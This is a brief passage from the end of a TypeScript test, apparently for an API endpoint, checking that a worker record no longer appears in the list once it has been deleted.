      headers: { cookie: aliceCookie },
    });
    expect(
      (workersAfterDel.json().workers as WorkerRecord[]).some((w) => w.id === workerId),
    ).toBe(false);
  });
});
